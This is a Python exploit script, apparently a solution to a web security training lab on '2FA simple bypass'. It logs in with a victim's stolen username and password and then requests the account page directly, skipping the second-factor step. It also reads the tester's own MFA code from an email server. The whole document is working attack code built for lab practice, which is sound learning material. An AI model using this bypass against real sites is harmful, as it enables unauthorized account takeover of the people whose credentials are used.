# python authentication_solution_7.py -t https://0a1a00ed034779978222153a0043006d.web-security-academy.net/ -e https://exploit-0a55009003f579d082ee144701d70039.exploit-server.net/ -u wiener -p peter -vu carlos -vp montoya --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import sys
import json

class AuthenticationExploit:
    def __init__(self, target_url, email_url, username, password, victim_username, victim_password, proxy=None):
        self.url = target_url.rstrip('/')
        self.email = email_url.rstrip('/')
        self.username = username
        self.password = password
        self.victim_username = victim_username
        self.victim_password = victim_password
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=False # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")

    def login(self, username, password, headers=None, follow_redirects=False):
        login_url = f"{self.url}/login"

        data = {
            "username": username,
            "password": password,
        }
        print(f"[-] DEBUG: {data}")

        res = self.session.post(login_url, data=data, headers=headers, follow_redirects=follow_redirects)
        
        return res

    def get_mfa_code(self, headers=None, follow_redirects=False):
        email_url = f"{self.email}/email"

        res = self.session.get(email_url, headers=headers, follow_redirects=follow_redirects)

        match = re.findall(r"(?<=Your\ssecurity\scode\sis\s).*(?=\.)", res.text)
        if match[0]:
            print(f"[-] DEBUG: {match[0]}")
            return match[0]
        
        return None

    def submit_mfa_code(self, mfa_code, headers=None, follow_redirects=False):
        login_url = f"{self.url}/login2"

        data = {
            "mfa-code": mfa_code
        }

        res = self.session.post(login_url, data=data, headers=headers, follow_redirects=follow_redirects)
        
        return res

    def logout(self, headers=None, follow_redirects=False):
        logout_url = f"{self.url}/logout"

        res = self.session.get(logout_url, headers=headers, follow_redirects=follow_redirects)
        
        return res

    def get_dashboard(self, headers=None, follow_redirects=False):
        dashboard_url = f"{self.url}/my-account"

        res = self.session.get(dashboard_url, headers=headers, follow_redirects=follow_redirects)
        
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: 2FA simple bypass")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-e", "--email", required=True, help="Email URL (e.g. https://exploit-xxx.exploit-server.net)")
    parser.add_argument("-u", "--username", required=True, help="Input valid username")
    parser.add_argument("-p", "--password", required=True, help="Input valid password")
    parser.add_argument("-vu", "--victim-username", required=True, help="Input victim username")
    parser.add_argument("-vp", "--victim-password", required=True, help="Input victim password")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.email, args.username, args.password, args.victim_username, args.victim_password, args.proxy)

    res_login_valid_username_password = exploit_bot.login(
        username=exploit_bot.username,
        password=exploit_bot.password,
        follow_redirects=True
    )
    print(f"[-] DEBUG: {res_login_valid_username_password.status_code}")

    mfa_code = exploit_bot.get_mfa_code()

    res_submit_mfa_code = exploit_bot.submit_mfa_code(mfa_code=mfa_code, follow_redirects=True)
    print(f"[-] DEBUG: {res_submit_mfa_code.status_code}")

    res_logout = exploit_bot.logout()
    print(f"[-] DEBUG: {res_logout.status_code}")

    res_login_victim = exploit_bot.login(
        username=exploit_bot.victim_username,
        password=exploit_bot.victim_password,
        follow_redirects=True
    )
    print(f"[-] DEBUG: {res_login_victim.status_code}")

    res_get_dashboard = exploit_bot.get_dashboard(follow_redirects=True)

    if 'Log out' in res_get_dashboard.text:
        print(f"[*] Solved lab!")
    
if __name__ == "__main__":
    main()
